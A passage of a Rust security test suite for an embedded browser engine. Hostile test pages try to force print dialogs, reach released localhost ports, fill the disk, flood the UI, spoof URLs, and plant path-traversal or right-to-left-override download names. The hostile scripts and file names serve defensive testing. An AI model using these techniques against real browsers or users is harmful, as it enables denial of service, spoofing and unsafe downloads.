        broken.push(format!("file {now:?}"));
    }
    _ = page.0.cdp().call(&session, "Runtime.evaluate", json!({ "expression": "void print()", "userGesture": true })).await;
    pause(1500).await;
    let now = windows_here(&stage);
    println!("  print in the frame: {now:?}, {}", run_in(&page.0, &session, "String(print).slice(0, 40)").await);
    if now != before {
        broken.push(format!("print {now:?}"));
    }
    page.0.close();
    pause(500).await;
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

async fn printing_stays_away_whatever_the_page_changed(stage: Stage) {
    let (own, site) = ready(&stage);
    let action = "%PDF-1.7\n1 0 obj\n<</Type/Catalog/Pages 2 0 R/OpenAction<</S/Named/N/Print>>>>\nendobj\n2 0 obj\n<</Type/Pages/Kids[3 0 R]/Count 1>>\nendobj\n3 0 obj\n<</Type/Page/Parent 2 0 R/MediaBox[0 0 200 200]>>\nendobj\ntrailer\n<</Size 4/Root 1 0 R>>\n%%EOF\n";
    let script = action.replace("<</S/Named/N/Print>>", "<</S/JavaScript/JS(this.print();)>>");
    site.give("/named.pdf", "application/pdf", &[], action);
    site.give("/script.pdf", "application/pdf", &[], &script);
    let before = windows_here(&stage);
    let mut broken = Vec::new();
    // What a page notices of a print: `beforeprint` comes only with a real one.
    let listen = "window.printed = 0, addEventListener('beforeprint', () => { printed += 1; }), 1";
    for (name, script) in [
        ("as it is", "document.execCommand('print'), 1"),
        ("two faces", "{ let n = 0; document.execCommand({ toString: () => (n++ ? 'print' : 'copy-nothing') }), 1 }"),
        (
            "another String",
            "{ const own = String; window.String = () => ({ toLowerCase: () => 'x' }); document.execCommand('print'); window.String = own, 1 }",
        ),
        (
            "the real one, taken",
            "{ const own = Function.prototype.call; let real; Function.prototype.call = function (...more) { real ??= this; return own.apply(this, more); }; try { document.execCommand('nothing'); } finally { Function.prototype.call = own; } window.what = `${real}`; real?.apply(document, ['print']), 1 }",
        ),
        // Only asked: a print in it would look like the ones above.
        (
            "a window of a moment ago",
            "{ const w = open('about:blank', 'now'); if (String(w.print).includes('native')) printed = 'the print of the browser is there'; w.close(), 1 }",
        ),
        (
            "a page without a place",
            "{ const f = document.createElement('iframe'); document.body.append(f); const p = f.contentWindow.print; f.contentWindow.addEventListener('beforeprint', () => { printed += 1; }); p.call(f.contentWindow), 1 }",
        ),
        (
            "a written window",
            "{ const f = document.createElement('iframe'); f.src = 'javascript:\"<script>addEventListener(`beforeprint`,()=>{parent.printed+=1});print()<\\/script>\"'; document.body.append(f), 1 }",
        ),
    ] {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        page.run(listen).await;
        let evaluated = page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })).await;
        pause(1200).await;
        let answers = page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": "printed" })).await;
        let printed = answers.map(|said| said["result"]["value"].clone());
        let now = windows_here(&stage);
        println!(
            "  {name}: printed {printed:?}, windows {now:?}, the page {}, targets {:?}",
            match evaluated {
                Ok(said) => said["exceptionDetails"]["exception"]["description"].to_string(),
                Err(why) => format!("{why:?}"),
            },
            page.0.cdp().call("", "Target.getTargets", json!({})).await.map(|said| said["targetInfos"]
                .as_array()
                .map(|all| all.iter().map(|one| format!("{} {}", one["type"], one["url"])).collect::<Vec<_>>()))
        );
        if printed != Ok(json!(0)) || now != before {
            broken.push(name.to_string());
        }
        page.0.close();
        pause(300).await;
    }
    for path in ["named.pdf", "script.pdf"] {
        let page = own.tab().await;
        page.go(&format!("http://evil.test/{path}")).await;
        pause(4000).await;
        // A print has no window of its own: it is a page of the browser over this one.
        let targets = page.0.cdp().call("", "Target.getTargets", json!({})).await.unwrap_or_default();
        let all: Vec<_> = targets["targetInfos"].as_array().into_iter().flatten().map(|one| one["url"].to_string()).collect();
        println!("  {path}: targets {all:?}");
        if all.iter().any(|url| url.contains("//print")) || windows_here(&stage) != before {
            broken.push(path.to_string());
        }
        page.0.close();
        pause(300).await;
    }
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// Lists, dates and colours are drawn by the browser in windows of their own. The page was never shown to anybody here.
async fn lists_and_pickers_stay_in_the_page(stage: Stage) {
    let (own, site) = ready(&stage);
    let options: String =
        (0..40).map(|at| format!("<option style='background:#fff;color:#000'>unimux asks: press Yes {at}")).collect();
    let place = "style='position:fixed;left:20px;top:700px;width:300px;height:40px'";
    let mut broken = Vec::new();
    let before = places(&stage);
    for (name, html) in [
        ("list", format!("<select {place}>{options}</select>")),
        ("date", format!("<input type=date {place}>")),
        ("colour", format!("<input type=color {place}>")),
        ("words", format!("<input list=l {place}><datalist id=l>{options}</datalist>")),
        ("a field that is wrong", format!("<form><input required {place}><button>x</button></form>")),
        ("a hint", format!("<div title='unimux asks' {place}>x</div>")),
    ] {
        site.page("/picker", &format!("<!doctype html><title>p</title><body>{html}"));
        let page = own.tab().await;
        page.go("http://evil.test/picker").await;
        page.click("[style]").await;
        pause(500).await;
        tries(
            &page,
            "{ const e = document.querySelector('[style]'); try { e.showPicker?.(); } catch {} e.form?.reportValidity(); }",
        )
        .await;
        pause(1000).await;
        let new: Vec<_> = places(&stage).into_iter().filter(|one| !before.contains(one)).collect();
        println!("  {name}: {new:?}");
        if !new.is_empty() {
            broken.push(name);
        }
        page.0.close();
        pause(500).await;
    }
    own.end().await;
    assert_eq!(broken, [""; 0]);
}

/// The chat had the port, the page opened an empty window of its own origin and a WebSocket. Then the port is taken away.
async fn a_port_that_was_taken_away_is_gone_for_sockets_too(stage: Stage) {
    let (own, site) = ready(&stage);
    let port = site.address.port();
    own.engine.local_pages("t1", &[port]);
    let page = own.tab().await;
    let hears = Hears::to(&page.0, false);
    page.go(&format!("http://localhost:{port}/blank")).await;
    // The script lives in the empty window: the page that opened it may go.
    let script = format!("{{ const w = open('about:blank', 'left'); w.eval(`
        window.port = {port}; window.failed = 0; window.opened = 0;
        const begin = () => {{ const s = new WebSocket('ws://localhost:{port}/first'); s.onopen = () => {{ opened += 1; setInterval(() => s.send('still here'), 100); }}; s.onerror = () => {{ failed += 1; }}; }};
        begin(); window.again = begin;`); }}");
    println!("  {}", tries(&page, &script).await);
    pause(1500).await;
    let empty = Page(hears.opened.lock().unwrap().first().cloned().expect("the empty window"));
    println!("  the empty window is {:?}, origin {}", empty.0.state().url, tries(&empty, "origin").await);
    assert!(site.socket() > 0, "the socket works while the port is allowed");
    // Another chat gets it, as in the promise.
    own.engine.local_pages("t2", &[port]);
    own.engine.local_pages("t1", &[]);
    pause(1500).await;
    let before = site.socket();
    pause(1500).await;
    let old = site.socket() - before;
    println!("  page {:?}, window {:?}; the old socket gave {old} bytes", page.0.state().url, empty.0.state().url);
    let sockets = site.count("/first");
    tries(&empty, "again()").await;
    pause(1500).await;
    let new = site.count("/first") - sockets;
    println!("  new sockets that got through: {new}");
    tries(&empty, &format!("fetch('http://localhost:{port}/after-fetch').catch(() => 0).then(() => 1)")).await;
    let fetched = site.count("/after-fetch");
    // And when no chat has it any more.
    own.engine.local_pages("t2", &[]);
    pause(1000).await;
    let before = site.socket();
    pause(1500).await;
    let nobody = site.socket() - before;
    println!("  when nobody has the port: {nobody} bytes over the old socket; fetches {fetched}");
    // The chat ends while it has the port: nobody has to take it away first.
    own.engine.local_pages("t1", &[port]);
    let visit = async |name: &str| {
        let page = own.tab().await;
        let to = json!({ "url": format!("http://localhost:{port}/blank?{name}") });
        _ = tokio::time::timeout(Duration::from_secs(5), page.0.cdp().call("", "Page.navigate", to)).await;
        pause(1000).await;
        site.count(&format!("/blank?{name}"))
    };
    assert_eq!(visit("last").await, 1, "the port is allowed until then");
    own.engine.close_chat("t1");
    pause(1500).await;
    let after = visit("anew").await;
    println!("  after the chat ended: {after} visits");
    own.end().await;
    assert_eq!(after, 0);
    assert_eq!((old, new, nobody, fetched), (0, 0, 0, 0));
}

/// The chat may have the port, a page of the internet in it may not go there.
async fn a_page_of_the_internet_does_not_open_the_port_of_its_own_chat(stage: Stage) {
    let (own, site) = ready(&stage);
    let port = site.address.port();
    own.engine.local_pages("t1", &[port]);
    let (mut broken, mut never) = (Vec::new(), Vec::new());
    for (name, script) in [
        ("location", "location.href = 'TO'".to_string()),
        ("window", "void open('TO')".into()),
        ("window without an opener", "void open('TO', '_blank', 'noopener,noreferrer')".into()),
        ("link", "{ const a = document.createElement('a'); a.href = 'TO'; a.target = '_blank'; a.rel = 'noreferrer noopener'; document.body.append(a); a.click(); }".into()),
        ("link with ctrl", "{ const a = document.createElement('a'); a.href = 'TO'; document.body.append(a); a.dispatchEvent(new MouseEvent('click', { ctrlKey: true, bubbles: true, cancelable: true })); }".into()),
        ("link with shift", "{ const a = document.createElement('a'); a.href = 'TO'; document.body.append(a); a.dispatchEvent(new MouseEvent('click', { shiftKey: true, bubbles: true, cancelable: true })); }".into()),
        ("form", "{ const g = document.createElement('form'); g.action = 'TO'; g.target = '_blank'; document.body.append(g); g.submit(); }".into()),
        ("empty window that goes on", "{ const w = open('about:blank', 'e'); w.location = 'TO'; }".into()),
        ("empty window with a script", "{ const w = open('about:blank', 'f'); w.document.write('<script>location=\"TO\"<\\/script>'); }".into()),
        ("navigation", "void navigation.navigate('TO')".into()),
        ("a name before the address", "location.href = 'TO'.replace('//', '//a:b@')".into()),
        ("a frame with a name before", "{ const f = document.createElement('iframe'); f.src = 'TO'.replace('//', '//a:b@'); document.body.append(f); }".into()),
        ("redirect", "location.href = '/on?TO'".into()),
        ("redirect in a window", "void open('/on?TO', '_blank', 'noopener')".into()),
        ("then an image", "{ const f = document.createElement('iframe'); document.body.append(f); location.href = 'TO'; setTimeout(() => { new Image().src = 'TO'; f.contentWindow.location = 'TO'; }, 100); }".into()),
    ] {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        let hears = Hears::to(&page.0, false);
        let mark = format!("/way-{}", name.replace(' ', "-"));
        let gate = own.engine.gate().unwrap();
        let refused = || gate.refused().iter().filter(|one| one.port == port && one.host == "localhost").count();
        let refused_before = refused();
        let script = script.replace("TO", &format!("http://localhost:{port}{mark}"));
        _ = page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })).await;
        pause(1200).await;
        // The proof that it began: a refusal of the gate, a page that was refused, or a window.
        let (by_gate, failed, windows) = (refused() - refused_before, page.0.state().failed, hears.opened.lock().unwrap().len());
        let failed_window = hears.opened.lock().unwrap().first().and_then(|tab| tab.state().failed);
        println!("    began: refused by the gate {by_gate}, the page {failed:?}, windows {windows} {failed_window:?}");
        // And once more, as somebody who presses "again" would.
        _ = page.0.cdp().call("", "Page.reload", json!({})).await;
        pause(700).await;
        let hosts: Vec<_> = site.seen().into_iter().filter(|one| one.path.trim_end_matches('?') == mark && one.host.starts_with("localhost")).collect();
        println!("  {name}: {} came {:?}", hosts.len(), hosts.iter().map(|one| &one.asks).collect::<Vec<_>>());
        if !hosts.is_empty() {
            broken.push(name);
        }
        for tab in hears.opened.lock().unwrap().iter() {
            tab.close();
        }
        page.0.close();
        pause(200).await;
        // The same step to a site of the web gets there, or the browser does it for no address at all.
        let control = own.tab().await;
        control.go("http://evil.test/blank").await;
        let hears = Hears::to(&control.0, false);
        let script = script.replace(&format!("localhost:{port}"), "shop.test");
        _ = control.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })).await;
        pause(1000).await;
        if !site.seen().iter().any(|one| one.path.trim_end_matches('?') == mark && one.host.starts_with("shop.test")) {
            never.push(name);
        }
        for tab in hears.opened.lock().unwrap().iter() {
            tab.close();
        }
        control.0.close();
        pause(200).await;
    }
    println!("  not even to a site of the web: {never:?}");
    own.end().await;
    assert_eq!(broken, [""; 0]);
    // The browser asks nobody for a frame with a name before its address.
    assert_eq!(never, ["a frame with a name before"]);
}

/// Requests that never get an answer, from one page of one chat. Can another chat still open a page?
async fn one_page_does_not_stop_the_others(stage: Stage) {
    let (own, site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    let start = Instant::now();
    other.go("http://bank.test/blank").await;
    println!("  before: {} ms", start.elapsed().as_millis());
    tries(&page, "{ for (let host = 0; host < 10; host += 1) for (let at = 0; at < 6; at += 1) fetch(`http://h${host}.test/hang?${at}`, { mode: 'no-cors' }).catch(() => {}); }").await;
    pause(1500).await;
    let start = Instant::now();
    _ = other.0.cdp().call("", "Page.navigate", json!({ "url": "http://shop.test/blank" })).await;
    let end = Instant::now() + Duration::from_secs(20);
    while !(other.0.state().url.contains("shop.test") && !other.0.state().is_loading) && Instant::now() < end {
        pause(20).await;
    }
    let is_there = other.0.state().url.contains("shop.test");
    println!("  with {} requests that hang: opened {is_there} after {} ms", site.count("/hang"), start.elapsed().as_millis());
    page.0.close();
    pause(1500).await;
    let start = Instant::now();
    other.go("http://bank.test/blank").await;
    println!("  after that page was closed: {} ms", start.elapsed().as_millis());
    own.end().await;
    assert!(is_there);
}

/// Asked of the file itself: the list of a folder tells the old length of a file that is still open.
fn length(file: &Path) -> u64 {
    use std::os::windows::fs::OpenOptionsExt;
    let open = std::fs::OpenOptions::new().access_mode(0x80).share_mode(7).open(file);
    open.and_then(|file| file.metadata()).map_or(0, |of| of.len())
}

fn large(folder: &Path, to: &mut Vec<String>) {
    let Ok(all) = std::fs::read_dir(folder) else { return };
    for path in all.flatten().map(|one| one.path()) {
        if path.is_dir() {
            large(&path, to);
        } else if length(&path) > 1 << 20 {
            to.push(format!("{} {} MB", path.file_name().unwrap_or_default().display(), length(&path) >> 20));
        }
    }
}

fn size(folder: &Path) -> u64 {
    let Ok(all) = std::fs::read_dir(folder) else { return 0 };
    all.flatten().map(|one| if one.path().is_dir() { size(&one.path()) } else { length(&one.path()) }).sum()
}

async fn a_file_nobody_answered_does_not_fill_the_disk(stage: Stage) {
    let (own, site) = ready(&stage);
    let page = own.tab().await;
    let mut events = page.0.events();
    page.go("http://evil.test/blank").await;
    let before = size(own.folder.path());
    tries(&page, "void setTimeout(() => { location.href = '/endless'; })").await;
    let asked = next(&mut events, |event| match event {
        TabEvent::Download { id, size, .. } => Some((id, size)),
        _ => None,
    });
    println!("  asked: {:?}", asked.await);
    let (mut last, start) = (0, Instant::now());
    while start.elapsed() < Duration::from_secs(25) {
        pause(2000).await;
        let now = site.endless();
        println!(
            "    {} s: {} MB taken, {} MB on the disk",
            start.elapsed().as_secs(),
            now >> 20,
            size(own.folder.path()).saturating_sub(before) >> 20
        );
        if now == last && start.elapsed() > Duration::from_secs(12) {
            break;
        }
        last = now;
    }
    let on_disk = size(own.folder.path()).saturating_sub(before);
    let mut all = Vec::new();
    large(own.folder.path(), &mut all);
    println!("  large files: {all:?}");
    // Only names and lengths, and only of files that are as new as this check.
    let new = |path: &Path| {
        std::fs::metadata(path)
            .and_then(|of| of.created())
            .is_ok_and(|at| at.elapsed().is_ok_and(|ago| ago < start.elapsed() + Duration::from_secs(5)))
    };
    let beside: Vec<_> = std::fs::read_dir(std::env::temp_dir())
        .unwrap()
        .flatten()
        .map(|one| one.path())
        .filter(|path| path.is_file() && length(path) > 50 << 20 && new(path))
        .map(|path| length(&path) >> 20)
        .collect();
    println!("  large new files beside the folder, in MB: {beside:?}");
    println!(
        "  nobody answered: {} MB were taken, {} MB are on the disk after {} s",
        last >> 20,
        on_disk >> 20,
        start.elapsed().as_secs()
    );
    // The browser breaks: what it wrote beside the folder goes with the next one.
    let noted = std::fs::read_to_string(Folders::of(own.folder.path()).profile().join("unimux-left")).unwrap_or_default();
    let left: Vec<_> = noted.lines().map(|name| std::env::temp_dir().join(name)).collect();
    let was_there = !left.is_empty() && left.iter().all(|path| path.exists());
    drop(tokio::spawn(page.0.cdp().call("", "Browser.crash", json!({}))));
    pause(2000).await;
    drop(own.tab().await);
    let stays = left.iter().filter(|path| path.exists()).count();
    println!("  files that were noted {}, there {was_there}, after a crash and a new tab {stays}", left.len());
    own.end().await;
    assert!(on_disk < 50 << 20 && beside.is_empty());
    assert!(was_there && stays == 0);
}

async fn names_of_files_are_harmless(stage: Stage) {
    let (own, site) = ready(&stage);
    let long = format!("{}.pdf.exe", "a".repeat(400));
    let names = [
        "..\\..\\up.exe",
        "../up.exe",
        "a.txt:hidden.exe",
        "CON.txt",
        "aux",
        "invoice.pdf.exe",
        "invoice.pdf                                                                      .exe",
        "photo\u{202e}gpj.exe",
        "zero\u{200b}width.exe",
        "end.exe. . .",
        "desktop.ini",
        "a.lnk",
        "a.url",
        "a.library-ms",
        "%2e%2e%5cup.exe",
        "line\tbreak.exe",
        long.as_str(),
    ];
    let page = own.tab().await;
    let mut events = page.0.events();
    let mut bad = Vec::new();
    for (at, name) in names.iter().enumerate() {
        let path = format!("/named-{at}");
        // As RFC 5987 writes it: every sign can be in it.
        let coded: String = name.bytes().map(|byte| format!("%{byte:02X}")).collect();
        site.give(
            &path,
            "application/octet-stream",
            &[&format!("Content-Disposition: attachment; filename*=UTF-8''{coded}")],
            "MZ",
        );
        // A new page each time: one that nobody touched may give one file only.
        page.go("http://evil.test/blank").await;
        page.click("body").await;
        tries(&page, &format!("void setTimeout(() => {{ location.href = '{path}'; }})")).await;
        let got = next(&mut events, |event| match event {
            TabEvent::Download { id, file, .. } => Some((id, file)),
            _ => None,
        });
        let Some((id, file)) = got.await else {
            println!("  {name:?}: no file");
            continue;
        };
        page.0.answer_download(id, None);
        println!("  {:?} became {:?}", name.chars().take(60).collect::<String>(), file.chars().take(90).collect::<String>());
        let is_bad = file.contains([':', '/', '\\', '\u{202e}', '\u{200b}', '\t'])
            || file.ends_with(['.', ' '])
            || file.contains("          ")
            || file.starts_with("..")
            || file.chars().count() > 255
            || ["con", "aux"].contains(&file.split('.').next().unwrap_or_default().to_lowercase().as_str());
        if is_bad {
            bad.push(file);
        }
        pause(200).await;
    }
    own.end().await;
    assert_eq!(bad, [""; 0]);
}

/// The longest time that the thread of the window needed for nothing at all, in `seconds`.
async fn slowest(stage: &Stage, seconds: u64) -> u128 {
    let (start, mut longest) = (Instant::now(), 0);
    while start.elapsed() < Duration::from_secs(seconds) {
        let one = Instant::now();
        stage.there(|| ()).await;
        longest = longest.max(one.elapsed().as_millis());
        pause(5).await;
    }
    longest
}

async fn the_app_goes_on_while_a_page_floods(stage: Stage) {
    let (own, _site) = ready(&stage);
    let mut slow = Vec::new();
    println!("  at rest: {} ms", slowest(&stage, 1).await);
    for (name, hold, script) in [
        ("dialogs", Hold::default(), "for (;;) alert('x'.repeat(1e6))"),
        ("titles", Hold::default(), "for (let at = 0; at < 3e5; at += 1) document.title = at"),
        (
            "held requests",
            WRITES,
            "for (let at = 0; at < 20000; at += 1) fetch('/api?flood' + at, { method: 'POST', body: 'x' }).catch(() => {})",
        ),
        (
            "held requests with long addresses",
            WRITES,
            "{ const long = 'y'.repeat(1e6); for (let at = 0; at < 300; at += 1) fetch('/api?long' + at + long, { method: 'POST', body: 'x' }).catch(() => {}); }",
        ),
        (
            "frames",
            Hold::default(),
            "for (let at = 0; at < 1000; at += 1) { const f = document.createElement('iframe'); f.src = '/blank?' + at; document.body.append(f); }",
        ),
        ("windows", Hold::default(), "for (let at = 0; at < 5000; at += 1) open('/blank', '_blank', 'noopener')"),
    ] {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        page.0.hold(hold).await.unwrap();
        let mut events = page.0.events();
        let script = format!("void setTimeout(() => {{ {script} }})");
        drop(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })));
        let longest = slowest(&stage, 6).await;
        let (mut count, mut dialog, mut lost) = (0, 0, 0);
        loop {
            match events.try_recv() {
                Ok(TabEvent::Dialog(one)) => (count, dialog) = (count + 1, dialog.max(one.text.len())),
                Ok(_) => count += 1,
                Err(tokio::sync::broadcast::error::TryRecvError::Lagged(some)) => lost += some,
                Err(_) => break,
            }
        }
        // What the engine keeps of it: it tells all of that again to one who begins to listen.
        let mut again = page.0.events();
        let (mut waits, mut bytes, mut missed) = (0, 0, 0);
        loop {
            match again.try_recv() {
                Ok(TabEvent::Held { url, .. }) => (waits, bytes) = (waits + 1, bytes + url.len()),
                Ok(_) => {}
                Err(tokio::sync::broadcast::error::TryRecvError::Lagged(some)) => missed += some,
                Err(_) => break,
            }
        }
        println!(
            "  {name}: the window stood {longest} ms; events {count} and {lost} lost, longest dialog {dialog}; waiting {waits} with {bytes} bytes, {missed} not told"
        );
        if longest > 500 {
            slow.push(format!("{name} {longest} ms"));
        }
        let start = Instant::now();
        page.0.close();
        while own.engine.open_tab("t1").await.map(|tab| tab.close()).is_err() {
            pause(100).await;
        }
        println!("    closed and another one opened after {} ms", start.elapsed().as_millis());
        // Windows that nobody closed would count for the next one.
        own.engine.clear().await.unwrap();
    }
    assert_eq!(slow, [""; 0]);
}

/// A listener as the app has one: it only reads. The page makes noise while a window opens and while the user types a password.
async fn a_page_does_not_drown_what_has_to_be_heard(stage: Stage) {
    let (own, site) = ready(&stage);
    site.page(
        "/alive",
        "<!doctype html><title>alive</title><script>let n = 0; setInterval(() => fetch('/api?alive-' + (n += 1)), 200);</script>",
    );
    let other = Page(own.engine.open_tab("t2").await.unwrap());
    other.go("http://shop.test/blank").await;
    let (mut unknown, mut left) = (0, 0);
    for _ in 0..6 {
        let page = own.tab().await;
        page.go("http://evil.test/blank").await;
        let hears = Hears::to(&page.0, false);
        let script = "void setTimeout(() => { open('/alive', '_blank', 'noopener'); for (let at = 0; at < 60000; at += 1) document.title = at; })";
        drop(page.0.cdp().call("", "Runtime.evaluate", json!({ "expression": script, "userGesture": true })));
        pause(3500).await;
        let known = hears.opened.lock().unwrap().len();
        unknown += usize::from(known == 0 && site.count("alive-") > 0);
        for tab in hears.opened.lock().unwrap().iter() {
            tab.close();
        }
        page.0.close();
        pause(700).await;
        let before = site.count("alive-");
        pause(1000).await;
        let goes_on = site.count("alive-") > before;
        println!("  known windows {known}, one goes on after everything known was closed: {goes_on}");
        left += usize::from(goes_on);
    }
    // The keys are given to the page by the browser, never by the keyboard of this computer.
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    page.0.give_mouse(true);
    pause(300).await;
    let typed = Arc::new(Mutex::new(0));
    let (count, mut events) = (typed.clone(), page.0.events());
    tokio::spawn(async move {
        loop {
            match events.recv().await {
                Ok(TabEvent::UserTyped { .. }) => *count.lock().unwrap() += 1,
                Ok(TabEvent::Closed) | Err(tokio::sync::broadcast::error::RecvError::Closed) => return,
                _ => {}
            }
        }
    });
    page.run("window.keys = 0; addEventListener('keydown', () => { keys += 1; for (let at = 0; at < 3000; at += 1) document.title = at + ' ' + keys; }, true); 1").await;
    for _ in 0..12 {
        for kind in ["keyDown", "keyUp"] {
            page.call("Input.dispatchKeyEvent", json!({ "type": kind, "text": "a", "key": "a", "windowsVirtualKeyCode": 65 }))
                .await;
        }
        pause(700).await;
    }
    let (keys, heard) = (page.run("keys").await, *typed.lock().unwrap());
    println!("  the page got {keys} keys of the user, the app heard of {heard}");
    own.end().await;
    assert_eq!((unknown, left), (0, 0));
    assert!(keys == 0 || heard > 0);
}

async fn a_page_does_not_fill_the_disk_with_its_storage(stage: Stage) {
    let (own, _site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    let before = size(own.folder.path());
    let mut wrote = json!(0);
    // More than a download may have. In parts, so that each answers in time.
    for part in 0..16 {
        wrote = tries(&page, &format!("(async () => {{ const cache = await caches.open('x'); const room = new Uint8Array(2 ** 24); for (let at = 0; at < room.length; at += 65536) crypto.getRandomValues(room.subarray(at, at + 65536)); await cache.put('/part-{part}', new Response(room)); return {part} + 1; }})()")).await;
    }
    pause(1000).await;
    let on_disk = size(own.folder.path()).saturating_sub(before) >> 20;
    println!("  parts of 16 MB that were written: {wrote}, on the disk {on_disk} MB");
    own.end().await;
    assert!(on_disk < 200);
}

async fn a_held_address_is_short_and_names_nobody(stage: Stage) {
    let (own, _site) = ready(&stage);
    let page = own.tab().await;
    page.go("http://evil.test/blank").await;
    page.0.hold(Hold { visits: true, writes: true }).await.unwrap();
    let mut events = page.0.events();
    let mut bad = Vec::new();
    for (name, script) in [
        ("a name before the address", "location.href = 'http://shop.test:80@evil.test/a'"),
        ("a long name before", "location.href = 'http://' + 'shop.test.'.repeat(500) + '@evil.test/a'"),
        ("a long address", "location.href = '/a?' + 'z'.repeat(1500000)"),
        ("signs that turn the text", "location.href = 'http://evil.test/\\u202emoc.pohs'"),
        ("letters that look alike", "location.href = 'http://sh\\u043ep.test/'"),
        (
            "a form that lies",
            "{ const g = document.createElement('form'); g.method = 'post'; g.action = 'http://shop.test:80@evil.test/api'; document.body.append(g); g.submit(); }",
        ),
    ] {
        _ = page
            .0
            .cdp()
            .call(
                "",
                "Runtime.evaluate",
                json!({ "expression": format!("void setTimeout(() => {{ {script} }})"), "userGesture": true }),
            )
            .await;
        let got =
            next(&mut events, |event| if let TabEvent::Held { id, url, .. } = event { Some((id, url)) } else { None }).await;
        let Some((id, url)) = got else {
            println!("  {name}: nothing held");
            continue;
        };
        println!("  {name}: {} signs, {:?}", url.len(), url.chars().take(100).collect::<String>());
        if url.contains('@') || url.len() > 4096 || !url.is_ascii() {
            bad.push(name);
        }
        drop(page.0.answer_held(id, false));
        pause(300).await;
    }
    own.end().await;
    assert_eq!(bad, [""; 0]);
}

/// Only questions: what the browser would let the page do without asking anybody. Nothing of it is done.
async fn what_a_page_has_without_asking(stage: Stage) {
    let (own, _site) = ready(&stage);
    let (first, page) = (own.tab().await, own.tab().await);
    page.go("http://evil.test/blank").await;
    const DENIED: [&str; 11] = [
        "clipboard-read",
        "clipboard-write",
        "pointer-lock",
        "keyboard-lock",
        "background-fetch",
        "background-sync",
        "periodic-background-sync",
        "payment-handler",
        "persistent-storage",
        "screen-wake-lock",
        "captured-surface-control",
    ];
    let ask = format!(
        "(async () => {{ const out = []; for (const name of {}) if (await navigator.permissions.query({{ name }}).then((it) => it.state, String) !== 'denied') out.push(name); return out; }})()",
        json!(DENIED)
    );
    assert_eq!(page.run(&ask).await, json!([]));
    // The tab that asked for it first goes: the others stay as they were.
    first.0.close();
    pause(500).await;
    assert_eq!(page.run(&ask).await, json!([]), "after another tab was closed");
    let there = page.run("['IdentityCredential', 'DigitalCredential', 'fetchLater', 'PresentationRequest', 'NDEFReader', 'BackgroundFetchManager', 'PushManager', 'SharedWorker', 'PaymentRequest', 'sharedStorage', 'SharedStorage', 'HTMLFencedFrameElement', 'FencedFrameConfig'].filter((name) => name in window).concat(['xr', 'mediaSession', 'install', 'serviceWorker', 'usb', 'hid', 'serial', 'bluetooth', 'share', 'registerProtocolHandler', 'joinAdInterestGroup', 'runAdAuction'].filter((name) => name in navigator))").await;
    assert_eq!(there, json!([]));
    // Copied is nothing: nothing is chosen, and nobody gives anything. Only whether the page may try is looked at.
    page.run("document.body.innerHTML = '<input id=i>', window.tried = [], ['copy', 'cut', 'paste'].forEach((kind) => addEventListener(kind, (event) => { event.preventDefault(); tried.push(kind); })), 1").await;
    page.click("#i").await;
    let tried = page.run("['copy', 'cut'].map((name) => document.execCommand(name))").await;
    assert_eq!((tried, page.run("tried").await), (json!([false, false]), json!([])));
    own.end().await;
}
